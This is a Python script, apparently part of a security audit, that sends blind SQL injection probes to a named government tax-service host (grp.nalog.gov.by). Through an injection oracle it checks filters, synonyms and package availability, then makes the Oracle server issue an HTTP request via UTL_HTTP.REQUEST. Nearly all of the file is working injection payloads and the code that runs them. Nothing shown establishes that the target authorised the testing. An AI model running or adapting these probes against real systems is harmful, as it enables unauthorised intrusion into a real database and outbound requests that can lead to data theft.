"""Достижим ли UTL_HTTP из слота инъекции (F-14).

Словарь уже дал ответ на вопрос о гранте: для `UTL_HTTP` в `ALL_TAB_PRIVS`
ровно одна строка, и она одновременно `GRANTEE='PUBLIC'` и
`PRIVILEGE='EXECUTE'`. То же для `UTL_FILE`. Прежний вывод отчёта «EXECUTE не
выдан» стоял на `USER_TAB_PRIVS`, который гранты роли PUBLIC не показывает.

Осталось объяснить, почему при этом вызов `UTL_HTTP.REQUEST` из слота
инъекции даёт ложь, а `DBMS_UTILITY` и `UTL_RAW` — истину. Три возможные
причины, и каждая проверяется отдельно:

  1. Фильтр приложения вырезает вызов пакета. Проверяется длиной литерала:
     `LENGTH('UTL_HTTP.')` — если точка после имени вырезается, длина падает.
     Контроли — точки у других пакетов, которые вызываются успешно.
  2. У сессии нет публичного синонима на пакет, и `ORA-00904` гасится
     приложением как «не найдено». Проверяется `ALL_SYNONYMS`.
  3. Функции просто нет в этой версии — тогда прежний вызов ничего не
     доказывал. Проверяется `ALL_ARGUMENTS`: есть ли `URLENCODE` и
     `BODY_HEX_TO_STRING` у какого-либо пакета.

Решающая проба — вызов `UTL_HTTP.REQUEST` к самому аудируемому хосту: если
`EXECUTE` действует, запрос уйдёт с сервера базы и вернётся код ответа.
Наружу запрос не идёт — цель внутри проверяемого периметра.

Запуск: python3 tools/grp/utl_http_reach.py
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402
import person_all as pa          # noqa: E402
from jdbc_src import LIMIT, log  # noqa: E402

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
OUT = os.path.join(ROOT, 'data', 'grp', 'utl_http_reach.json')

PROBES = [
    # --- 1. фильтр: вырезается ли точка после имени пакета ----------------
    ('фильтр: точка после UTL_HTTP',
     "LENGTH('UTL_HTTP.')=9"),
    ('фильтр: точка после DBMS_UTILITY (контроль)',
     "LENGTH('DBMS_UTILITY.')=13"),
    ('фильтр: точка после UTL_RAW (контроль)',
     "LENGTH('UTL_RAW.')=9"),
    ('фильтр: точка после UTL_FILE',
     "LENGTH('UTL_FILE.')=10"),
    ('фильтр: имя пакета с точкой и буквой',
     "LENGTH('UTL_HTTP.X')=10"),
    # --- 2. синонимы ------------------------------------------------------
    ('синоним на UTL_HTTP есть',
     "EXISTS(SELECT 1 FROM ALL_SYNONYMS WHERE TABLE_NAME='UTL_HTTP')"),
    ('синоним на UTL_FILE есть',
     "EXISTS(SELECT 1 FROM ALL_SYNONYMS WHERE TABLE_NAME='UTL_FILE')"),
    ('синоним на DBMS_UTILITY есть (контроль)',
     "EXISTS(SELECT 1 FROM ALL_SYNONYMS WHERE TABLE_NAME='DBMS_UTILITY')"),
    # --- 3. есть ли такие функции вообще ---------------------------------
    ('есть функция URLENCODE у какого-либо пакета',
     "(SELECT COUNT(*) FROM ALL_ARGUMENTS WHERE PROCEDURE_NAME='URLENCODE')!=0"),
    ('есть функция BODY_HEX_TO_STRING у какого-либо пакета',
     "(SELECT COUNT(*) FROM ALL_ARGUMENTS WHERE PROCEDURE_NAME='BODY_HEX_TO_STRING')!=0"),
    ('у UTL_HTTP есть строки в ALL_ARGUMENTS',
     "(SELECT COUNT(*) FROM ALL_ARGUMENTS WHERE PACKAGE_NAME='UTL_HTTP')!=0"),
    # --- 4. решающая проба: вызов к самому аудируемому хосту ---------------
    ('вызов UTL_HTTP.REQUEST к аудируемому хосту',
     "UTL_HTTP.REQUEST('http://grp.nalog.gov.by/') IS NOT NULL"),
    # --- контроли вызовов -------------------------------------------------
    ('контроль: UTL_RAW (PUBLIC, без эффектов)',
     "UTL_RAW.LENGTH(UTL_RAW.CAST_TO_RAW('a'))=1"),
    ('контроль: DBMS_UTILITY.GET_HASH_VALUE',
     "DBMS_UTILITY.GET_HASH_VALUE('a',1,1) IS NOT NULL"),
    ('контроль: несуществующий пакет',
     "UTL_NOPE_XYZ.FOO() IS NULL"),
]


def probe(cond):
    size = len(cond.encode('utf-8'))
    if size > LIMIT:
        log('  условие не помещается (%d б): %s' % (size, cond[:60]))
        return None
    try:
        return bool(pa.oracle(cond, mode='or'))
    except Exception as exc:  # noqa: BLE001 — сеть отвечает по-разному
        log('  ошибка: %s' % str(exc)[:60])
        return None


def main():
    pp.patch_timeout()
    state = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'note': ('Запрос к grp.nalog.gov.by уходит с сервера базы внутри '
                 'проверяемого периметра; наружу за пределы аудируемого хоста '
                 'ничего не уходит.'),
        'probes': [],
    }

    def save():
        with open(OUT, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)

    def run(item):
        title, cond = item
        return title, probe(cond)

    with ThreadPoolExecutor(max_workers=3) as pool:
        for title, value in pool.map(run, PROBES):
            state['probes'].append({'probe': title, 'result': value})
            log('%-52s %s' % (title, {True: 'да', False: 'нет', None: '?'}[value]))
            save()
    log('записано: %s' % OUT)


if __name__ == '__main__':
    main()
